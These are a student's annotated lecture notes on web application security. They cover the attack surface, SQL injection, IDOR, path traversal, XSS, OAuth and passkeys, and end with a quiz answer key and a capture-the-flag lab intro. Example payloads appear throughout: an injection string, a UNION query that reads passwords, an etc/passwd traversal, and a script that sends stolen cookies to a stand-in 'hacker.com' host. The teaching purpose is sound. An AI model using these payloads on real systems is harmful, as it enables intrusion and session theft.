## Attack Surface
### The Golden Rule of Web Security
**Never Trust the Client**
* **The Client is Compromised**: The browser is
entirely under the user’s control.
* **Manipulation**: Users can modify HTML, bypass JS
validation, change HTTP headers, and edit cookies.
* **Implication**: Client-side validation (e.g., JS regex for
passwords) is for **User Experience (UI), not
Security**.
* **Rule**: All security validation must happen on the
**Server**.

Why do we never trust the client?
* The client is outside of your control, runs on the users machine, if the machine is compromised, the browser is compromised
* the machine is not who you think they are


### Attack Surface
* **The server** — what the application reads and runs:
forms, uploads, URL parameters, headers, cookies;
API endpoints nobody links to, objects nobody
checks (BOLA), fields nobody meant you to set
(mass assignment); and the supply chain.
* * Has potentially objects exposed in a rest API
* * Has maybe fields in the input that are possible that are not meant to be set by the user
* * Whole supply chain, all of it is software that runs on the server that could have vulnerabilities
* **The client** — what runs in the browser:
```innerHTML = location.```hash is DOM XSS in one line;
tokens in localStorage; a hacked chat widget reads
the payment form (Magecart); a key written into the
JavaScript is a key everybody has.
* * What runs on the browser could be attacked
* * location.hash = Gives a hash symbol "#", what does "#" mean? It sends a reference to the server in Javascript, stuff on the client side might be sent to the server this way
* * * This can be achieved with a code injection with a malicious html code
* * Could run arbitrary code from the users side
* * **tokens**: could be stored in the localstorage
* * * can contain cookies and access tokens
* * * attacker could send themselves session keys to take over users sessions
* * * to do this, the attacker would need to have other users poisoned or affected by malicious code
* * **A hacked widget**: purpose is to read the payment form, this is a common attack surface, the attacker just needs to be able to expose an import to have access to whatever the user types in the credit card field
* * * Who's at fault? ME as the developer not the third party tools
* **The person** — who is asked to decide: phishing
and social engineering; the help desk and the reset
flow; consent screens
* * Resetting a password: What is the procedure for that on your site?
* * * can this be abused by the attacker:
* * * Yes, attackers can use social engineering "I want to access my dead grandmothers facebook account to look at photos"

---

## OWASP
### OWASP
* **Open Web Application Security Project ([OWASP](https://owasp.org/))**
A non-profit foundation that works to improve
software security.
* **The OWASP Top 10**: A standard awareness
document representing the most critical security
risks to web applications.
* Community content on attacks and defenses:
https://owasp.org/www-community/

### OWASP 2025 vs. 2021
<img width="523" height="154" alt="image" src="https://github.com/user-attachments/assets/24dab064-5b23-410e-b7ff-918f6db26c2a" />

Main problems stay largely the same:
* Broken Access Control
* Security Misconfiguration
* Software Supply Chain Failures
* ...

---

## Key Vulnerabilities
### Injection (SQL Injection / SQLi)
**Scenario**: untrusted data arrives as part of a command.
**The code**:

```
query = "SELECT * FROM users " +
"WHERE name = '" + userIn + "'";
```
* What is wrong with this?
* This gets all of the names from the users table where the name is equal to the user input
* * But the userIn is just a string, it could be anything, single quote

**The attack**: ' OR '1'='1 closes the string and
comments out the rest:

```SELECT * FROM users WHERE name = '' OR '1'='1'```
* In this case you would get ALL results from the table, because of the totaligy 1=1 is always true, so you can get every record from every table

**Result**: every record
**Or another table** (**with** UNION):

```
SELECT name , grade FROM grades WHERE student = 10050
UNION SELECT username , password FROM users
```
* Union appends the results
* So the first select gets the name and grade
* union then appends the second set username and password
* essentially this works if the number of columns are the same between two tables
* so you could get technically everything

* How to prevent this type of stuff?
* * Don't concatenate user input, always treat is as a pure string, not as a command
* * treat as data not as a command


### Fixing SQL Injection
**The Solution**: parameterised queries.
* Never concatenate input into the SQL string.
* Let the driver bind it: placeholders, not quotes.
* The value arrives as data, never as code.

### Insecure Direct Object Refernces (IDOR)
Direct access to an object by user-supplied input, with
**no authorization check**.
**The attack**: ```GET /student/grades?id=10050``` is yours; change
the ID and ```...?id=10051``` returns another student’s grades.
**The fix**:
* Check ownership on the server, every time: 
```if (current_user.id != grade.student_id) return 403;```
* UUIDs raise the cost of enumeration; they do not
replace that check.


### Filenames From the User
The client picks a name; the server resolves it.
**Path traversal** — the name climbs out of the directory:
```GET /files?file =../../../../ etc/passwd```
* can be used to get arbitrary files on the server
* Need to make sure that the client doesn't have permission to access the directory that they shouldn't have access to

**Local file inclusion** — the name picks the code:
```
include ($_GET['page ']);
// ?page=about.php , or ?page =../ uploads /shell.php
```
* In PHP this includes whatever page name what the user supplies
* this can be intentional you want them to see the about page or whatever
* problem with this, this accesses the file and executes the code within the file supplied by the user
* * the problem is directing to a file that is uploaded and execute code
* The dangerous part of this is the $_GET[].. it reads and executes

**Fix for both**: never take a path from the request —
resolve it and check it is still inside the root, or have a
fixed map of names to files.

### Cross-Site Scripting (XSS)
**Concept**: The attacker attacks other users, not the
database.
**The Mechanism**:
1. Attacker posts a comment:
```<script >sendCookiesToAttacker ()</ script >```
2. Server saves the comment.
3.  When you view the page, your browser executes
the script.
The Fix: encoding, not filtering — the defences slide
below.

* if you get the user to execute code on the page, the attacker can access cookies and sessions from the user and act as them
* For this to work, the attacker needs to inject the malicious code where other users can see it, like in a chat application (discord), you write text: everyone sees it
* * this is called cross-site scripting (XSS)

**The Fix**: encoding, not filtering — the defences slide
below.

### XSS Variants
**Reflected XSS**:
* Input is immediately returned in the error message
or search result.
* Attack: site.com/search?q=<script>... (Sent via
Email).
* * Here the attacker can inject a script into the query and have the server execute it
**Attribute Injection**:
* Breaking out of HTML attributes to add event
handlers.
* Code: <img src="user.jpg" alt="USER_INPUT">
* Input: " onload="alert(1)
* Result: <img ... alt="" onload="alert(1)">
* * Here the user supplied input escaped the quote and created an executable javascript

### The Kill Chain: Stealing Sessions
How does an alert box lead to account takeover? (see onload=alert(1)) this is the alert box
**Goal**: steal the session ID (cookie) or the JWT and be
the user. A JWT is header.payload.signature: base64url,
not encryption — anyone can read it, and a guessable
secret can forge it.
1. **Access**: The script reads the sensitive data.
```
var secret = document .cookie; // Or localStorage
```
* * Here the attacker is reading the cookies
2. **Exfiltration**: The script sends the data to the
attacker.
```
fetch('http :// hacker .com/ collect ?cookie ='
+ secret );
```
* * The cookie that was just stolen now get's sent to this url
* * this is crafting their own requests to the web server
3. **Result**: Attacker checks their server logs, copies the
session ID, and logs in as the victim.

### XSS Defenses
**Context-Aware Encoding (The Primary Defense)**
* Encode special characters before rendering: <
becomes &lt;, so it is text and not code.
* Most modern frameworks do this automatically.
**HttpOnly Cookies (Defense in Depth)**
* Flag session cookies HttpOnly: JavaScript cannot
* * HttpOnly: javascript no longer reads the cookies
read document.cookie.
* If XSS still succeeds the attacker does not get the
session ID (but may still act as the user).
**Content Security Policy (CSP)**
* An HTTP header naming which scripts may run:
Content-Security-Policy: default-src 'self'.
* * by setting the content-security you ensure that only code is run by the page itself and reduces place where the attacker can put code injections

* Do not try to enforce the defense yourself, most frames do this already, you will get it wrong

### Broken Authentication
Usually a logic or configuration error, not a code bug.
**Common Mistakes**:
* Weak password policies (Allowing ”123456”).
* No lockout mechanism (Allowing Brute Force).
* Session IDs in the URL (visible in history/logs).

_What turns a leaked hash table into passwords — salt,_
_work factor, a wordlist — is in lecture 5._

**The Fix**:
* Multi-Factor Authentication (MFA).
* * defeats weak passwords
* Use standard libraries for session management
and authentication.
* Don’t roll your own crypto!
* * use well-established crypto libraries, attackers have already tried to attack these for thousands of hours and if they haven't succeeded already you are probably safe

---

## Authentication Beyond Passwords

### Delegated Identity: OAuth 2.0 and OIDC
* **The problem**: every site that keeps its own
password store is another place to lose one, and
users reuse passwords anyway.
* **The move**: the application never sees the
password. An identity provider authenticates the
user; the application receives a **token** instead.
* * The token acts as proof for the user: Yes I am user X and the website can act as me
* **OAuth 2.0** delegates authorisation: an access
token, limited by scopes, lets a client call an API on
your behalf.
* * Limits the scope to what the bearer of the token can do
* * the client can then call an API on the users behalf
* **OIDC (OpenID connect)** adds the identity layer: a signed ID token
that says who authenticated.
* * adds an identity layer
* * gives an ID token saying WHO authenticated that user
* **SSO** (Single Sign-On): one identity provider, many
applications that trust it.


### The Authorisation Code Flow

<img width="510" height="318" alt="image" src="https://github.com/user-attachments/assets/2c6c1840-11f7-4524-9e4c-59f5c8c66c79" />

* **Resource owner**:
* * person that owns the resource, like a file on google drive
* **Application**:
* * makes an authorisation request to a service (OAuth) on behalf of the user
* * in the request there is a state so it can't be replayed by an attacker
* **OAuth Service**:
* * after the authorisation request there is a communication between the application and OAuth service
* The resource owner then has to supply their credentials so the auth service knows who they are dealing with
* then the auth service asks the application if the user is allowed to do what they are requesting to do
* After the consent is given, the auth sends a code via browser (short lived)
* the application then uses the code to talk directly to the auth service to ask for a request token
* the oAuth then sends the token back
* then the application makes an API request with the token included in the header
* * typically as a bearer / authorization
* the token proves to the resource that the application is allowed to access it
* the resource sends a check token to the authorization and if it's valid THEN the resource get's send back to the OAuth service and the user can proceed

### Federated Identity: Pros and Cons
* **Buys**: fewer passwords, one place to revoke access,
and **passkeys** — a public-key credential bound to
the site’s origin, so there is nothing to phish.
* **Costs**: the application trusts a third party, and must
check the **redirect URI** — the classic OAuth bug,
where a forged callback steals the code.
* * Not checking the redirect properly can lead to the attacker stealing the token/code
* **Costs: consent phishing** — a real login page, asked
to grant a real scope to the wrong application.
* * Users just press consent, but they need to be careful to read whether the resource asking for their consent is the correct one, not a malicious fake one
* **For a person**: a password manager beats memory;
a passkey beats both.

* Can be easy to revoke access to resources, just tell your google account for example I no longer want to grant access to resource x and y.


### OAuth: The Principles It Skipped
_Each is a principle skipped at design time; each fix was_
_bolted on afterwards._

* **Least Privilege**: a bearer token is authority. Fix:
sender-constrained tokens.
* **Complete Mediation**: redirect_uri is believed as
sent. Fix: exact match, state, PKCE (Public key encryption).
* **Fail-Safe Defaults**: PKCE was optional, and secrets
went to clients that cannot keep them. Fix: both
mandatory.
* **Economy of Mechanism**: four grants, and each
pair of flows brought an attack. Fix: the extras go.

**To look up**: §7.9 [consent phising](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.9), §7.13 [redirection](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.13), §7.15 [mix-up](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-v2-1#section-7.15).


### Passkeys (WebAuthn): No Shared Secret
* **A key pair per account**: the private key is stored
safely (enclave, TPM or password manager); the
server keeps only the public key.
* **Enrol and sign in are one ceremony**: the site
sends a challenge and its origin; the device makes a
key, or signs the challenge with the key.
* **Nothing is shared**: a stolen user table holds public
keys — the key signs for the real origin only.

**Pros (vs. passwords)**: nothing to reuse, guess or phish.
**Problems**: stolen device, account recovery
**Combines with OAuth**: OAuth delegates access, a
passkey proves identity

* How does a passkey work?
* * you create a private key which is stored safely and the server holds the public key
* * the private key is stored in a secure location
* * the private key and public key are unique to each site

* Account recovery is a problem:
* if your device gets stolen, which holds your private key, you are screwed, you can't actually login if the resource only supports passKeys

---

## Defensive Architecture
### How to Build Secure Apps
* **Defense in Depth**: Layered security. If the firewall
fails, authentication holds. If Auth fails, input
validation holds.
* * have multiple layers of security
* **Least Privilege**: The web server should not run as
root. The DB user should not have DROP TABLE
rights.
* * The webserver/DB should only have the access rights that they **need** and nothing more than that, the principle of least priviledge
* * like the DB should not be allowed to drop the whole database
* **Reduce the Attack Surface**: Fewer dependencies,
less user input, ...
* * less user input, less dependencies: Look and actually check if you **need** them
* **No security by obscurity**: a hidden URL is not a
control — robots.txt, /.git and /backup are found
by anyone who looks.
* * hiding things, making things long and hard to guess = They are NOT security
* * * make things harder for the attacker, but not impossible
* * * robots.txt: its a file that webscrapers read on your server and tells them which folders NOT to look at
* **Logging and Alerting**
* **Testing**
* Take guidance from the OWASP Top 10
* * to see what are common mistakes people made and see if you made them as well

---

## The Security Toolbox
### The Hacker's Toolbox: Warning
```
Warning
Some of these tools are powerful. Using them on
networks or websites you do not own (or do not have
explicit written permission to test) can be illegal.
Only use these on:
* Your own projects.
* Official practice environments (e.g., OWASP Juice
Shop, HackTheBox).
```

### Browser Tools
What the browser tells you before you send anything
yourself.
* Browser Developer Tools (F12):
* * Network Tab: See API requests, headers, and
parameters hidden from the UI.
* * Storage Tab: Check for sensitive data in LocalStorage
or Cookies.

### Crafting a Request by Hand
The browser’s own request, with two things changed: what
it asks for, and who it claims to be.
**Start from a real one**: F12 → Network → right-click →
Copy as cURL. Then change one thing and send it:
```
curl -i 'http ://127.0.0.1:8080/ grades ?id =10051 ' \
-H 'Cookie : session = eyJhbGciOi ... '
```
* -i prints status and headers: a 200 carrying
somebody else’s data is the whole flag.
* A session cookie is a bearer credential, like the
OAuth token — which is why HttpOnly matters and
why stealing one needs no password.

### Automated Scanners: What They Find,
What They Miss
* **nmap –script vuln** — a network scanner’s
vulnerability scripts: known services, known CVEs.
* **Gobuster / Dirb** — guess paths from a wordlist:
/admin, /backup, /.git; or just fetch robots.txt,
which lists the paths the owner did not want
crawled.
* **Nikto** — server versions, default files, header trivia.
* **SQLMap** — automates injection once somebody
has found it.

They find what is known and reachable. They do not find
that an ID has no ownership check, or that a signing secret
is guessable.

### Interception Proxies
| Burp Suite (Community Edition) | OWASP ZAP (Zed Attack Proxy) |
| ---- | ---- |
| Acts as a “Man-in-the-Middle” between your browser and the server.| The open source alternative to Burp.| 
| Repeater: capture a request, change one parameter, send it, read the reply. Rinse and repeat. | Offers automated scanning. |

---

## Further Studies
* What is **Cross-Site Request Forgery (CSRF)?** How
does it differ from XSS, how is it mitigated, and
where does it appear in the OWASP Top 10?
* What is **Server-Side Request Forgery (SSRF)?** What
are the potential risks? What are mitigation means
for it? Where does it appear in the OWASP Top 10?
* Research **Insecure Deserialization** (part of OWASP
category A08: Software or Data Integrity Failures).
If an attacker modifies a serialized object (e.g., in a
cookie), how can this lead to Remote Code
Execution (RCE) upon deserialization?

---

# Quiz 8:

1. A developer creates a registration form using HTML tags <input type="email">, <input type="password"> and a JavaScript function that checks if the password is at least 12 characters long. Why are these measures insufficient for security?
```
An attacker can bypass the browser and send raw HTTP requests directly to the server.
```
2. Which of the following components are considered part of a web application's "Attack Surface"? (Select all that apply)
```
* The hidden ?debug=true parameter that the developer forgot to remove.
* A third-party JavaScript library used to display charts (e.g., Chart.js).
* The HTTP User-Agent header sent by the browser.
* The API endpoint /api/v1/deleteAccount that has no UI button linked to it.
```

3. You are reviewing a colleague's code. They attempt to prevent SQL Injection by writing a function that deletes the characters ' (single quote) and ; (semicolon) from all user input. How would you evaluate this approach?
```
It is insecure; attackers can often use other characters or encodings to bypass "blacklists."
```

4. In the context of an SQL Injection attack, what is the primary function of the payload ' OR '1'='1?
```
To alter the logic of the SQL statement so the WHERE clause always evaluates to true.
```

5. An attacker successfully exploits a Cross-Site Scripting (XSS) vulnerability on a banking website. What is the most likely immediate consequence?
```
The attacker's script executes in the victim's browser, allowing them to hijack the victim's session.
```

6. Which of the following mechanisms help mitigate the risk of XSS? (Select all that apply)
```
* Setting the HttpOnly flag on session cookies.
* Implementing a Content Security Policy (CSP).
* Context-aware Output Encoding (converting < to &lt;).
```

7. You log into a web application and notice the URL is site.com/profile?user_id=450. You change the number to 451 and suddenly see another user's private email and address. What specific vulnerability have you discovered?
```
Insecure Direct Object Reference (IDOR)
```

8. In the authorisation-code flow, which of these travel through the browser rather than over the back channel between the application and the provider?
```
* The authorisation code, in the query string of the redirect.
* The state value the client issued earlier, returned with the code.
```

9. An API endpoint takes `PUT /api/users/42` and binds the whole JSON body to the user record. A client sends `{"email":"a@b.c","role":"admin"}`, and the reply shows `"role":"admin"`. What went wrong?
```
Mass assignment: the framework wrote fields the client was never meant to set.
```

10. You have updated every library listed in your project's configuration file to the latest secure version. However, a security scan still blocks your deployment, citing a critical vulnerability in a library you did not install and does not appear in your configuration file. What is the most likely explanation?
```
It is a Transitive Dependency (a dependency of one of your dependencies) buried deep in the tree.
```
---


Lab 8: The Glass House
* **Fifteen flags against F-Corp**: ten standalone flaws,
and a five-step chain.
* **One way in**: an SSH tunnel to the jump host
```
ssh -N -L 14173:127.0.0.1:14173 -l <user> 130.208.246.187
```
* **Start at the board**, http://127.0.0.1:14173/lab
It lists every flaw with a short hint.
* **Flags are the deliverable**: no report — verify at
the drop point and submit on Canvas.
* Keep a record of what you did so you can repeat it!
(Or write a shell script.)